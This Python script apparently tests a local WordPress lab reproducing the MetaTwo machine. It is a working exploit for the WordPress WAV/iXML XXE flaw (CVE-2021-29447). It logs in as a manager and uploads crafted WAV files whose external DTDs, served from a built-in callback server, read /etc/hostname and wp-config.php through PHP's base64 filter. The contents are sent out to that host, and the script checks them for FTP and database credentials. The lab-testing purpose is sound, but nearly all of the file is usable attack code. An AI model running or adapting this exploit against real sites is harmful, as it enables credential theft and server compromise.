#!/usr/bin/env python3
"""Fail-closed live WordPress WAV/iXML XXE file disclosure test."""
import base64
import http.server
import socketserver
import threading
import struct
import http.cookiejar
import os
import re
import urllib.parse
import urllib.request
import uuid
from pathlib import Path
import time

base = "http://%s:%s" % (os.getenv("METATWO_TEST_HOST", "127.0.0.1"), os.getenv("METATWO_HTTP_PORT", "18080"))
password = os.environ.get("METATWO_WP_MANAGER_PASSWORD") or Path("/tmp/metatwo-manager-password").read_text().strip()
cookies = http.cookiejar.CookieJar()
class LocalRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        # WordPress may emit a canonical URL without the Docker host port.
        # Preserve the externally mapped origin while retaining the path.
        target = urllib.parse.urlsplit(newurl)
        origin = urllib.parse.urlsplit(base)
        if target.hostname in (origin.hostname, "127.0.0.1", "localhost"):
            newurl = base + urllib.parse.urlunsplit(("", "", target.path, target.query, target.fragment))
        return super().redirect_request(req, fp, code, msg, headers, newurl)

opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookies), LocalRedirect())
def fetch(path, data=None, headers=None):
    request = urllib.request.Request(base + path, data=data, headers=headers or {})
    with opener.open(request, timeout=30) as response:
        return response.read().decode("utf-8", "replace"), response.geturl()

form = urllib.parse.urlencode({
    "log": "manager", "pwd": password, "wp-submit": "Log In",
    "redirect_to": base + "/wp-admin/upload.php", "testcookie": "1",
}).encode()
fetch("/wp-login.php")
fetch("/wp-login.php", form)
page, url = fetch("/wp-admin/media-new.php")
if "wp-login.php" in url or "media-new.php" not in url:
    raise SystemExit("FAIL: manager cannot access media uploader: " + url)
# The classic uploader's _wpnonce is tied to media-form. Extract from its
# actual HTML rather than assuming a hard-coded value.
match = re.search(r"""name=["']_wpnonce["']\s+value=["']([^"']+)""", page)
if not match:
    match = re.search(r"""value=["']([^"']+)["']\s+name=["']_wpnonce["']""", page)
if not match:
    raise SystemExit("FAIL: media-new.php did not expose an upload nonce")
nonce = match.group(1)

# Two-phase XXE verification:
# 1) prove external parameter-entity expansion with a harmless callback;
# 2) prove file disclosure through the exact WordPress CVE-2021-29447 DTD
#    structure documented by independent MetaTwo writeups.
leaks = []
dtd_hits = 0
probe_hits = 0
nested_hits = 0
value_probe_hits = 0
file_callback_hits = 0
callback_query_lengths = []
callback_query_prefixes = []
probe_received = threading.Event()
nested_received = threading.Event()
value_probe_received = threading.Event()
php_file_probe_payloads = []
php_file_probe_received = threading.Event()
file_received = threading.Event()

class Callback(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        global dtd_hits, probe_hits, nested_hits, value_probe_hits, file_callback_hits
        route = urllib.parse.urlsplit(self.path)
        if route.path == "/probe.dtd":
            dtd_hits += 1
            payload = (
                '<!ENTITY % test SYSTEM "http://host.docker.internal:18765/probe-hit">\n'
                '%test;\n'
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        elif route.path == "/probe-hit":
            probe_hits += 1
            probe_received.set()
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")
        elif route.path == "/nested.dtd":
            dtd_hits += 1
            payload = (
                '<!ENTITY % init "<!ENTITY &#x25; trick SYSTEM \'http://host.docker.internal:18765/nested-hit\'>">\n'
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        elif route.path == "/nested-hit":
            nested_hits += 1
            nested_received.set()
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"ok")
        elif route.path == "/file-probe.dtd":
            dtd_hits += 1
            payload = (
                '<!ENTITY % file SYSTEM "http://host.docker.internal:18765/value.txt">\n'
                '<!ENTITY % init "<!ENTITY &#x25; trick SYSTEM \'http://host.docker.internal:18765/?p=%file;\'>">\n'
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        elif route.path == "/value.txt":
            value = b"METATWOFILEPROBE"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(value)))
            self.end_headers()
            self.wfile.write(value)
        elif route.path == "/php-file-probe.dtd":
            dtd_hits += 1
            payload = (
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/hostname">\n'
                '<!ENTITY % init "<!ENTITY &#x25; trick SYSTEM \'http://host.docker.internal:18765/?probe=%file;\'>">\n'
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        elif route.path == "/evil.dtd":
            dtd_hits += 1
            payload = (
                '<!ENTITY % file SYSTEM "php://filter/read=convert.base64-encode/resource=/var/www/metapress.htb/blog/wp-config.php">\n'
                '<!ENTITY % init "<!ENTITY &#x25; trick SYSTEM \'http://host.docker.internal:18765/?p=%file;\'>">\n'
            ).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/xml-dtd")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)
        elif route.path == "/":
            file_callback_hits += 1
            callback_query_lengths.append(len(route.query))
            callback_query_prefixes.append(route.query[:1])
            # Keep '+' intact: parse_qs would translate it into a space.
            key, separator, raw_value = route.query.partition("=")
            encoded = urllib.parse.unquote(raw_value.split("&", 1)[0]) if separator else ""
            if key == "probe":
                php_file_probe_payloads.append(encoded)
                php_file_probe_received.set()
            elif key == "p" and encoded == "METATWOFILEPROBE":
                value_probe_hits += 1
                value_probe_received.set()
            elif key == "p" and encoded:
                leaks.append(encoded)
                file_received.set()
        else:
            self.send_error(404)

    def log_message(self, fmt, *args):
        pass

class ReuseServer(http.server.HTTPServer):
    allow_reuse_address = True

server = ReuseServer(("0.0.0.0", 18765), Callback)
thread = threading.Thread(target=server.serve_forever, daemon=True)
thread.start()

def make_wav(xml_bytes, filename):
    pcm = b"\x00\x00" * 800
    fmt = struct.pack("<HHIIHH", 1, 1, 8000, 16000, 2, 16)
    def chunk(name, data):
        return name + struct.pack("<I", len(data)) + data + (b"\x00" if len(data) % 2 else b"")
    body = b"WAVE" + chunk(b"fmt ", fmt) + chunk(b"iXML", xml_bytes) + chunk(b"data", pcm)
    wav = b"RIFF" + struct.pack("<I", len(body)) + body
    boundary = "metatwo" + uuid.uuid4().hex
    def part(name, value, upload_name=None, content_type=None):
        disposition = 'form-data; name="%s"' % name
        if upload_name:
            disposition += '; filename="%s"' % upload_name
        headers = ('--%s\r\nContent-Disposition: %s\r\n' % (boundary, disposition)).encode()
        if content_type:
            headers += ('Content-Type: %s\r\n' % content_type).encode()
        return headers + b"\r\n" + value + b"\r\n"
    data = (
        part("_wpnonce", nonce.encode()) +
        part("_wp_http_referer", b"/wp-admin/media-new.php") +
        part("html-upload", b"Upload") +
        part("async-upload", wav, filename, "audio/wav") +
        ("--%s--\r\n" % boundary).encode()
    )
    return data, boundary

try:
    # Phase 1: isolate external DTD/entity resolution from local file access.
    probe_xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE ANY[<!ENTITY % remote SYSTEM '
        '"http://host.docker.internal:18765/probe.dtd">%remote;]>'
    ).encode() + b"\x00"
    probe_data, probe_boundary = make_wav(probe_xml, "metatwo-xxe-probe.wav")
    fetch("/wp-admin/media-new.php", probe_data, {"Content-Type": "multipart/form-data; boundary=" + probe_boundary})
    probe_received.wait(timeout=5)
    if not probe_hits:
        raise SystemExit("FAIL: external DTD fetched=%d but parameter entity callback missing" % dtd_hits)
    print("PASS: external DTD and parameter entity expansion confirmed")

    # Phase 2: prove nested parameter-entity declaration/expansion
    # independently from local-file stream-wrapper behavior.
    nested_xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE ANY[<!ENTITY % remote SYSTEM '
        '"http://host.docker.internal:18765/nested.dtd">%remote;%init;%trick;]>'
    ).encode() + b"\x00"
    nested_data, nested_boundary = make_wav(nested_xml, "metatwo-xxe-nested-probe.wav")
    fetch("/wp-admin/media-new.php", nested_data, {"Content-Type": "multipart/form-data; boundary=" + nested_boundary})
    nested_received.wait(timeout=5)
    if not nested_hits:
        raise SystemExit("FAIL: nested parameter entity declaration/expansion did not callback")
    print("PASS: nested parameter entity declaration and expansion confirmed")

    # Phase 3: verify external parameter-entity values are substituted inside
    # the nested callback URI before involving PHP's local file wrapper.
    value_xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE ANY[<!ENTITY % remote SYSTEM '
        '"http://host.docker.internal:18765/file-probe.dtd">%remote;%init;%trick;]>'
    ).encode() + b"\x00"
    value_data, value_boundary = make_wav(value_xml, "metatwo-xxe-value-probe.wav")
    fetch("/wp-admin/media-new.php", value_data, {"Content-Type": "multipart/form-data; boundary=" + value_boundary})
    value_probe_received.wait(timeout=5)
    if not value_probe_hits:
        raise SystemExit("FAIL: external parameter-entity value was not substituted into the callback URI")
    print("PASS: external parameter-entity value substitution confirmed")

    # Verify that PHP's base64 file wrapper resolves inside an external
    # parameter entity before attempting the larger wp-config.php file.
    php_file_probe_xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE ANY[<!ENTITY % remote SYSTEM '
        '"http://host.docker.internal:18765/php-file-probe.dtd">%remote;%init;%trick;]>'
    ).encode() + b"\x00"
    probe_data, probe_boundary = make_wav(php_file_probe_xml, "metatwo-xxe-php-file-probe.wav")
    fetch("/wp-admin/media-new.php", probe_data, {"Content-Type": "multipart/form-data; boundary=" + probe_boundary})
    php_file_probe_received.wait(timeout=5)
    if not php_file_probe_payloads:
        raise SystemExit("FAIL: PHP file wrapper returned no data inside external parameter entity")
    try:
        probe_content = base64.b64decode(php_file_probe_payloads[-1], validate=True)
    except (ValueError, UnicodeError):
        raise SystemExit("FAIL: PHP file wrapper probe returned invalid base64")
    if not probe_content:
        raise SystemExit("FAIL: PHP file wrapper probe returned an empty file")
    print("PASS: PHP base64 file wrapper resolves inside external parameter entity")

    # Reset probe-only callback counters. The following counts must come
    # exclusively from the wp-config.php disclosure attempt.
    leaks.clear()
    file_callback_hits = 0
    callback_query_lengths.clear()
    callback_query_prefixes.clear()
    value_probe_hits = 0

    # Phase 4: reproduce the exact external-DTD structure used by the
    # independently documented MetaTwo / CVE-2021-29447 path.
    file_xml = (
        '<?xml version="1.0"?>'
        '<!DOCTYPE ANY[<!ENTITY % remote SYSTEM '
        '"http://host.docker.internal:18765/evil.dtd">%remote;%init;%trick;]>'
    ).encode() + b"\x00"
    file_data, file_boundary = make_wav(file_xml, "metatwo-xxe-file-read.wav")
    fetch("/wp-admin/media-new.php", file_data, {"Content-Type": "multipart/form-data; boundary=" + file_boundary})
    file_received.wait(timeout=8)
finally:
    server.shutdown()
    server.server_close()

if not leaks:
    raise SystemExit(
        "FAIL: file disclosure callback missing (DTD=%d, simple=%d, nested=%d, file callbacks=%d, query lengths=%s, prefixes=%s)" %
        (dtd_hits, probe_hits, nested_hits, file_callback_hits, callback_query_lengths, callback_query_prefixes)
    )
for encoded in leaks:
    try:
        content = base64.b64decode(encoded, validate=True).decode("utf-8", "replace")
    except (ValueError, UnicodeError):
        continue
    if "DB_NAME" in content and "FTP_PASS" in content and "FTP_USER" in content:
        Path("/tmp/metatwo-wp-config.php").write_text(content, encoding="utf-8")
        print("PASS: WAV/iXML XXE read live wp-config.php including FTP credentials")
        break
else:
    sample = leaks[0] if leaks else ""
    print(
        "XXE disclosure diagnostics: callbacks=%d encoded_length=%d encoded_prefix=%r" %
        (len(leaks), len(sample), sample[:48]),
        flush=True,
    )
    raise SystemExit("FAIL: callback received data, but it did not match live wp-config.php")
